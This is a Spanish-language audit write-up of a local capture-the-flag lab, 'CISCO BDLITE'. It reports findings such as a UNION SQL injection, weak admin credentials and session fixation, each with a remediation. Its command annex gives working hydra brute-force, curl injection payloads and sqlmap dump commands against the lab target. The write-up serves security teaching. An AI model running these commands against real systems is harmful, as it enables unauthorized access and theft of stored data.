# Auditoría de seguridad — CISCO BDLITE

**Objetivo:** `172.17.0.2`  
**Laboratorio:** Whoami-Labs — CISCO BDLITE (SQL Injection)  
**Fecha de ejecución:** 2026-12-02  
**Entorno:** Kali GNU/Linux Rolling 2026.4, contenedor Docker local  
**Clasificación:** Entorno de laboratorio autorizado / uso exclusivamente formativo  
**Autor:** chifay

> **Nota de publicación:** las flags y credenciales están redactadas; en las
> capturas se ha difuminado el interior de las flags y las contraseñas.

---

## 1. Resumen ejecutivo

La aplicación **BDLITE** expone un portal administrativo en HTTP y un servicio SSH. La auditoría identificó una **inyección SQL crítica** en el buscador de activos (`/assets.php?search=`) que permite leer toda la base de datos SQLite: usuarios, activos y la tabla de secretos `vault_secrets`.

El acceso inicial se obtuvo mediante **fuerza bruta de credenciales** contra `/login.php`; la contraseña del usuario `admin` (redactada) se encontró en menos de un minuto usando un subconjunto de `rockyou.txt`. Una vez autenticado, el panel muestra una flag y el buscador vulnerable permite extraer las flags restantes, incluida la flag final del laboratorio.

**Resultado:** compromiso total de la confidencialidad de la base de datos y de los secretos alojados en ella.

| Métrica | Resultado |
|---|---|
| Puertos abiertos | 22/tcp (SSH), 80/tcp (HTTP) |
| Tecnología | Apache + PHP 8.2.36 + SQLite |
| Vulnerabilidad principal | SQL Injection (UNION) en `assets.php` |
| Acceso inicial | Credenciales débiles `admin:REDACTADO` |
| Impacto | Lectura completa de la BD y exfiltración de flags |
| Flag final | `CISCO_BDLITE{REDACTADO}` |

---

## 2. Alcance y metodología

### 2.1 Alcance

- IP objetivo: `172.17.0.2`.
- Servicios: HTTP/80 y SSH/22.
- Pruebas realizadas: reconocimiento, enumeración web, prueba de credenciales, explotación SQLi, revisión de código fuente del contenedor y validación con `sqlmap`.
- Fuera de alcance: post-explotación, movimiento lateral, persistencia y pruebas destructivas.

### 2.2 Metodología

1. **Reconocimiento:** `nmap -sV -sC -p-`, `whatweb`, `nikto`.
2. **Enumeración web:** `gobuster` sobre el árbol de directorios y archivos PHP.
3. **Prueba de autenticación:** `hydra` con un subconjunto de `rockyou.txt` (top 5000).
4. **Explotación:** login con credenciales obtenidas, enumeración de la BD mediante UNION SQLi y confirmación con `sqlmap`.
5. **Revisión de causa raíz:** inspección del código PHP de la imagen Docker (`assets.php`, `login.php`).
6. **Evidencia:** resultados seleccionados de herramientas en `evidence/` y capturas de terminal en `screenshots/`.

> **Nota sobre las instrucciones:** la URL indicada (`https://whoami-labs.com/laboratorios/cisco-bdlite`) devolvió **HTTP 404** durante la auditoría. El laboratorio se desplegó localmente con `startlab.sh` y la imagen `cisco-bdlite-sqli.tar`; el análisis se realizó sobre ese despliegue.

---

## 3. Superficie de ataque y reconocimiento

### 3.1 Puertos y servicios

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd (PHP 8.2.36)
|_http-title: BDLITE | Edge Telemetry & Asset Vault
```

- SSH con autenticación por contraseña habilitada (`publickey`, `password`).
- HTTP sin TLS. El servidor revela `X-Powered-By: PHP/8.2.36`.
- No se observan cabeceras de seguridad (`CSP`, `HSTS`, `X-Content-Type-Options`, `Referrer-Policy`, `Permissions-Policy`).

### 3.2 Rutas y endpoints

```text
assets.php           (302 -> login.php)
dashboard.php        (302 -> login.php)
index.php            (200)
login.php            (200)
logout.php           (302 -> login.php)
server-status        (403)
.htaccess            (403)
```

El flujo de la aplicación es:

1. `index.php`: portal informativo.
2. `login.php`: autenticación por usuario/contraseña.
3. `dashboard.php`: panel autenticado; muestra una flag de acceso.
4. `assets.php`: buscador de activos, autenticado, con el parámetro `search`.

---

## 4. Hallazgos

| ID | Hallazgo | Severidad | CWE |
|---|---|---|---|
| F1 | Inyección SQL en `assets.php?search=` | **Crítica** | CWE-89 |
| F2 | Credenciales administrativas débiles (`admin:REDACTADO`) | **Crítica** | CWE-521 / CWE-307 |
| F3 | Contraseñas almacenadas en texto plano | **Alta** | CWE-256 / CWE-312 |
| F4 | Secretos y flags almacenados en la BD y mostrados en el panel | **Alta** | CWE-200 |
| F5 | Ausencia de protección contra fuerza bruta | **Alta** | CWE-307 |
| F6 | Autenticación sobre HTTP sin cifrar | **Alta** | CWE-319 |
| F7 | Cookie de sesión sin `HttpOnly`, `Secure` ni `SameSite` | **Media** | CWE-1004 / CWE-614 |
| F8 | Cabeceras de seguridad ausentes y fuga de versión PHP | **Baja** | CWE-693 / CWE-200 |
| F9 | SSH expuesto con autenticación por contraseña | **Media** | CWE-521 |
| F10 | Mensajes de error SQL expuestos al usuario | **Baja** | CWE-209 |
| F11 | Fijación de sesión (no se regenera el ID tras el login) | **Media** | CWE-384 |

---

## 5. Hallazgos detallados

### F1 — Inyección SQL en el buscador de activos (Crítica)

**Endpoint:** `GET /assets.php?search=<valor>`  
**Requisito:** sesión autenticada.

El parámetro `search` se concatena directamente en la consulta SQL:

```php
$query = "SELECT id, asset_code, hostname, ip_addr, status FROM assets
          WHERE status = 'ACTIVE' AND hostname LIKE '%$search%'";
$result = @$db->query($query);
```

La consulta devuelve cinco columnas, lo que permite una inyección `UNION`:

```sql
' UNION SELECT id,asset_code,hostname,ip_addr,status FROM assets-- -
```

Con esa técnica se puede leer cualquier tabla. La enumeración de `sqlite_master` reveló:

```text
assets         (id, asset_code, hostname, ip_addr, status)
users          (id, username, password, role)
vault_secrets  (id, secret_key, secret_value)
```

**Evidencia:**

- `evidence/sqli_manual.txt`
- `evidence/sqlmap_vault.txt`
- `evidence/source/assets.php`
- `screenshots/03_sqli.png`
- `screenshots/04_sqlmap.png`

**Impacto:** lectura completa de la base de datos: credenciales, inventario de activos y secretos. Aunque la conexión se abre en modo `SQLITE3_OPEN_READONLY`, la confidencialidad queda totalmente comprometida.

**Remediación:**

- Usar consultas preparadas y parametrizadas:

```php
$stmt = $db->prepare(
    "SELECT id, asset_code, hostname, ip_addr, status
     FROM assets
     WHERE status = 'ACTIVE' AND hostname LIKE :search"
);
$stmt->bindValue(':search', '%' . $search . '%', SQLITE3_TEXT);
$result = $stmt->execute();
```

- Validar el parámetro con una lista blanca de caracteres y longitud máxima.
- Aplicar el principio de mínimo privilegio (la cuenta ya es de solo lectura; mantenerla así).
- Añadir un WAF como defensa en profundidad, sin sustituir la corrección del código.

---

### F2 — Credenciales administrativas débiles (Crítica)

La contraseña del usuario `admin` es una palabra común incluida en `rockyou.txt` (entrada temprana). Con un subconjunto de 5000 contraseñas, `hydra` la encontró en aproximadamente 46 segundos:

```text
[80][http-post-form] host: 172.17.0.2   login: admin   password: REDACTADO
1 of 1 target successfully completed, 1 valid password found
```

**Evidencia:** `evidence/hydra.txt`, `screenshots/02_acceso.png`.

**Impacto:** acceso administrativo no autorizado; el panel expone una flag y habilita el endpoint vulnerable a SQLi.

**Remediación:**

- Política de contraseñas robusta y comprobación contra listas de contraseñas filtradas.
- MFA para cuentas administrativas.
- Bloqueo temporal y limitación de intentos por cuenta/IP.
- Rotación inmediata de `admin:REDACTADO` y de cualquier credencial reutilizada.

---

### F3 — Contraseñas en texto plano (Alta)

La tabla `users` almacena las contraseñas sin hash:

```text
id | username | password               | role
1  | admin    | REDACTADO              | Administrator
2  | devuser  | REDACTADO              | Developer
```

**Evidencia:** `evidence/sqli_manual.txt`, `evidence/sqlmap_users.txt`.

**Impacto:** cualquier lectura de la BD (por SQLi, backup o acceso local) expone credenciales utilizables directamente; favorece el reuso y el movimiento lateral.

**Remediación:**

- Migrar a `password_hash()` con `PASSWORD_ARGON2ID` (o `bcrypt` con coste adecuado).
- No almacenar ni registrar contraseñas en claro.
- Forzar el cambio de contraseñas tras la remediación.

---

### F4 — Secretos y flags en la base de datos y en el panel (Alta)

La aplicación guarda secretos en la propia BD y los muestra en la interfaz:

- `dashboard.php` muestra la flag de acceso: `CISCO_BDLITE{REDACTADO}`.
- La tabla `assets` contiene una fila `FLAG-06` con la flag `CISCO_BDLITE{REDACTADO}`.
- La tabla `vault_secrets` contiene `FINAL_FLAG = CISCO_BDLITE{REDACTADO}`.

**Evidencia:** `screenshots/02_acceso.png`, `screenshots/03_sqli.png`, `screenshots/04_sqlmap.png`.

**Impacto:** exposición directa de secretos de negocio y de las flags del laboratorio.

**Remediación:**

- No almacenar secretos en la base de datos de la aplicación.
- Usar un gestor de secretos (Vault, AWS Secrets Manager, etc.) con control de acceso.
- Nunca mostrar secretos en el panel; si es imprescindible, usar referencias y auditoría.

---

### F5 — Sin protección contra fuerza bruta (Alta)

`hydra` realizó 5000 intentos en 46 segundos sin bloqueo, retraso progresivo ni CAPTCHA. No se observaron mecanismos de rate limiting en la respuesta.

**Evidencia:** `evidence/hydra.txt`.

**Impacto:** un atacante puede adivinar credenciales débiles y automatizar el acceso.

**Remediación:**

- Rate limiting por IP y por cuenta.
- Bloqueo temporal tras N fallos y alertas.
- MFA.
- `fail2ban`/WAF para el portal.
- Monitorizar picos de intentos fallidos.

---

### F6 — Autenticación sobre HTTP sin cifrar (Alta)

El portal solo escucha en HTTP/80. El formulario de login envía usuario y contraseña en claro; la cookie de sesión tampoco se marca como `Secure`.

**Evidencia:** `evidence/headers_index.txt`, `evidence/headers_login.txt`.

**Impacto:** interceptación de credenciales y secuestro de sesión en redes no confiables.

**Remediación:**

- Publicar el portal únicamente por HTTPS con un certificado válido.
- Redirigir HTTP a HTTPS y activar HSTS.
- Marcar las cookies como `Secure`.

---

### F7 — Cookie de sesión sin flags de seguridad (Media)

La respuesta de login establece:

```text
Set-Cookie: PHPSESSID=...; path=/
```

No incluye `HttpOnly`, `Secure` ni `SameSite`.

**Evidencia:** `evidence/headers_login.txt`.

**Impacto:** la cookie puede ser leída por JavaScript (XSS) o enviada en peticiones cruzadas (CSRF); sin `Secure` puede viajar por HTTP.

**Remediación:**

```php
session_set_cookie_params([
    'lifetime' => 0,
    'path' => '/',
    'secure' => true,
    'httponly' => true,
    'samesite' => 'Strict',
]);
session_start();
```

Además, regenerar el ID de sesión tras el login (`session_regenerate_id(true)`).

---

### F8 — Cabeceras de seguridad ausentes y fuga de versión (Baja)

`nikto` y la inspección manual confirman la ausencia de:

- `Content-Security-Policy`
- `Strict-Transport-Security`
- `X-Content-Type-Options`
- `Referrer-Policy`
- `Permissions-Policy`

También se revela `X-Powered-By: PHP/8.2.36`.

**Evidencia:** `evidence/nikto.txt`, `evidence/headers_index.txt`.

**Impacto:** mayor superficie para XSS/clickjacking y fingerprinting de la versión de PHP.

**Remediación:**

- Añadir las cabeceras anteriores en Apache/PHP.
- `expose_php = Off` y eliminar `X-Powered-By`.
- Mantener PHP y Apache actualizados.

---

### F9 — SSH con autenticación por contraseña (Media)

`nmap --script ssh-auth-methods` confirma:

```text
Supported authentication methods:
  publickey
  password
```

El login de `root` está deshabilitado, pero el servicio SSH acepta contraseñas y está publicado en el host (`2222:22` según `startlab.sh`).

**Evidencia:** `evidence/ssh_auth.txt`.

**Impacto:** superficie adicional para fuerza bruta y movimiento lateral si las credenciales se reutilizan.

**Remediación:**

- Deshabilitar `PasswordAuthentication`; usar solo claves.
- Restringir el origen con firewall y segmentación.
- `fail2ban` y alertas de autenticación.
- No publicar SSH fuera del entorno de laboratorio.

---

### F10 — Errores SQL expuestos (Baja)

Un valor malformado en `search` devuelve el error de SQLite al usuario:

```text
SQL Syntax Error: unrecognized token: "'"
```

El código muestra `$db->lastErrorMsg()` y suprime el fallo con `@$db->query(...)`.

**Evidencia:** `evidence/sqli_errors.txt`, `evidence/source/assets.php`.

**Impacto:** facilita la explotación y revela detalles del motor de BD.

**Remediación:**

- No mostrar errores internos al usuario; registrar el detalle en el servidor.
- Devolver un mensaje genérico y un identificador de correlación.
- Corregir la causa raíz (F1) y añadir validación de entrada.

---

### F11 — Fijación de sesión (Media)

La aplicación no regenera el ID de sesión después de un login correcto. Se comprobó que un `PHPSESSID` elegido por el atacante se mantiene y queda autenticado tras el login de la víctima:

```text
Cookie elegida: PHPSESSID=<cookie-fijada>
GET  /login.php      -> HTTP 200
POST /login.php      -> HTTP 302 -> dashboard.php
GET  /dashboard.php  -> HTTP 200 + flag
```

**Evidencia:** `evidence/session_fixation.txt`.

**Impacto:** un atacante puede fijar una sesión, hacer que la víctima inicie sesión y reutilizar después esa misma sesión autenticada.

**Remediación:**

- Llamar a `session_regenerate_id(true)` inmediatamente después de validar las credenciales.
- Activar `session.use_strict_mode = 1` en PHP.
- Mantener `HttpOnly`, `Secure` y `SameSite` en la cookie de sesión.

---

## 6. Cadena de explotación

1. **Reconocimiento:** `nmap` identifica SSH/22 y HTTP/80; `whatweb` y `gobuster` revelan `login.php`, `dashboard.php` y `assets.php`.
2. **Acceso inicial:** `hydra` con `rockyou.txt` (top 5000) obtiene `admin:REDACTADO`.
3. **Login:** `POST /login.php` devuelve `302` a `dashboard.php`; el panel muestra la flag de acceso.
4. **SQLi:** con la sesión de `admin`, el parámetro `search` de `assets.php` permite inyectar `UNION SELECT`.
5. **Exfiltración:** se enumeran `sqlite_master`, `assets`, `users` y `vault_secrets`; se obtienen las flags y credenciales en texto plano.
6. **Confirmación:** `sqlmap` identifica el parámetro como inyectable, confirma SQLite y vuelca `vault_secrets`.

---

## 7. Flags obtenidas

| Contexto | Flag |
|---|---|
| Panel de acceso (`dashboard.php`) | `CISCO_BDLITE{REDACTADO}` |
| Activo restringido (`assets`, fila `FLAG-06`) | `CISCO_BDLITE{REDACTADO}` |
| Secreto final (`vault_secrets.FINAL_FLAG`) | `CISCO_BDLITE{REDACTADO}` |

La flag final coincide con la esperada por el validador local de `startlab.sh`.

---

## 8. Controles existentes (aspectos positivos)

- El login usa **consultas preparadas**; no se encontró SQLi en `login.php`.
- Las salidas HTML se codifican con `htmlspecialchars()` en los puntos revisados.
- `dashboard.php` y `assets.php` verifican la sesión antes de mostrar contenido.
- La conexión SQLite se abre en modo **solo lectura**.
- El login de `root` por SSH está deshabilitado.
- `ServerTokens Prod` evita revelar la versión de Apache en la cabecera `Server`.
- El listado de directorios está deshabilitado (`Options -Indexes`).

Estos controles reducen el impacto de algunas clases de ataque, pero no compensan la SQLi ni las credenciales débiles.

---

## 9. Plan de remediación priorizado

### Inmediato (0–7 días)

1. Corregir la SQLi de `assets.php` con consultas preparadas.
2. Rotar `admin:REDACTADO`, `devuser` y cualquier credencial expuesta.
3. Retirar las flags/secretos de la BD y del panel.
4. Añadir rate limiting y bloqueo temporal al login.
5. Publicar el portal por HTTPS, marcar cookies como `Secure`/`HttpOnly`/`SameSite` y regenerar el ID de sesión tras el login.

### Corto plazo (1–4 semanas)

6. Migrar contraseñas a Argon2id/bcrypt y forzar su cambio.
7. Implementar MFA para administradores.
8. Añadir cabeceras de seguridad y deshabilitar `X-Powered-By`.
9. Suprimir errores SQL en las respuestas y centralizar logs.
10. Endurecer SSH (solo claves, restricción de origen, `fail2ban`).

### Medio plazo (1–3 meses)

11. Gestionar secretos con un vault dedicado y auditoría de accesos.
12. Añadir WAF/IDS y monitorización de intentos de autenticación y consultas anómalas.
13. Incorporar SAST/DAST y revisión de dependencias en CI/CD.
14. Aplicar segmentación de red y mínimo privilegio a nivel de contenedor/servicio.
15. Repetir la auditoría y verificar la eficacia de los controles.

---

## 10. Conclusión

BDLITE presenta un riesgo **crítico**: la combinación de credenciales administrativas débiles y una inyección SQL en un endpoint autenticado permite a un atacante leer toda la base de datos, incluidos usuarios, secretos y flags. La explotación es directa, reproducible y no requiere condiciones especiales.

La corrección debe empezar por la SQLi y la rotación de credenciales, seguidas de controles de autenticación, cifrado en tránsito y gestión de secretos. Los controles existentes (prepared statements en el login, escape de salida, sesión verificada y BD de solo lectura) son un buen punto de partida, pero no mitigan los hallazgos críticos.

---

## Anexo A — Evidencia

Los archivos incluidos están sanitizados: las flags y contraseñas aparecen redactadas.

| Archivo | Contenido |
|---|---|
| `evidence/nmap_full.txt` | Escaneo completo de puertos y servicios |
| `evidence/whatweb.txt` | Fingerprinting web |
| `evidence/gobuster.txt` | Enumeración de rutas |
| `evidence/nikto.txt` | Hallazgos de configuración y cabeceras |
| `evidence/hydra.txt` | Fuerza bruta y credenciales encontradas |
| `evidence/sqli_manual.txt` | Enumeración y volcado manual por UNION SQLi |
| `evidence/sqli_errors.txt` | Errores SQL expuestos por entradas malformadas |
| `evidence/sqlmap_vault.txt` | Confirmación y volcado de `vault_secrets` |
| `evidence/sqlmap_users.txt` | Volcado de usuarios (contraseñas redactadas) |
| `evidence/ssh_auth.txt` | Métodos de autenticación SSH |
| `evidence/headers_index.txt` | Cabeceras HTTP del portal |
| `evidence/headers_login.txt` | Cookie y cabeceras del login |
| `evidence/session_fixation.txt` | Prueba de fijación de sesión |
| `evidence/flags.txt` | Resumen de flags y validación con `startlab.sh` |
| `evidence/source/` | Código PHP revisado (causa raíz) |

## Anexo B — Capturas de terminal

### 01 — Reconocimiento

`nmap`, `whatweb` y `gobuster`.

![Reconocimiento](screenshots/01_recon.png)

### 02 — Acceso inicial

`hydra`, login y flag del panel. La contraseña y el interior de la flag están difuminados.

![Acceso inicial](screenshots/02_acceso.png)

### 03 — SQL Injection manual

Enumeración de tablas y extracción de flags mediante `UNION SELECT`.

![SQL injection manual](screenshots/03_sqli.png)

### 04 — Confirmación con sqlmap

`sqlmap` confirma la inyección y vuelca `vault_secrets`.

![Confirmación con sqlmap](screenshots/04_sqlmap.png)

En esta copia pública, el interior de las flags y las contraseñas está difuminado.

## Anexo C — Comandos principales

```bash
# Preparación de diccionarios
head -5000 /usr/share/wordlists/rockyou.txt > top5k.txt
# common.txt: /usr/share/seclists/Discovery/Web-Content/common.txt

# Reconocimiento
nmap -sV -sC -p- --min-rate 3000 172.17.0.2
whatweb -a 3 http://172.17.0.2
gobuster dir -u http://172.17.0.2 -w common.txt -x php -t 40
nikto -h http://172.17.0.2 -nointeractive

# Acceso inicial
hydra -l admin -P top5k.txt -t 16 -f 172.17.0.2 \
  http-post-form "/login.php:username=^USER^&password=^PASS^:F=Credenciales"

curl -s -c cookies.txt -d "username=admin&password=REDACTADO" \
  http://172.17.0.2/login.php -o /dev/null -w "%{http_code} -> %{redirect_url}\n"

# SQLi manual
curl -s -b cookies.txt -G \
  --data-urlencode "search=' UNION SELECT id,asset_code,hostname,ip_addr,status FROM assets-- -" \
  http://172.17.0.2/assets.php

curl -s -b cookies.txt -G \
  --data-urlencode "search=' UNION SELECT id,secret_key,secret_value,4,5 FROM vault_secrets-- -" \
  http://172.17.0.2/assets.php

# Confirmación
SID=$(awk '/PHPSESSID/{print $7}' cookies.txt)
sqlmap -u "http://172.17.0.2/assets.php?search=core" \
  --cookie="PHPSESSID=$SID" --batch --dbms=sqlite \
  --technique=U --dump -T vault_secrets
```

---

**Descargo:** todas las pruebas se realizaron en un laboratorio local autorizado, sin afectar sistemas de terceros. Las credenciales y flags documentadas pertenecen al entorno de práctica y deben considerarse comprometidas.
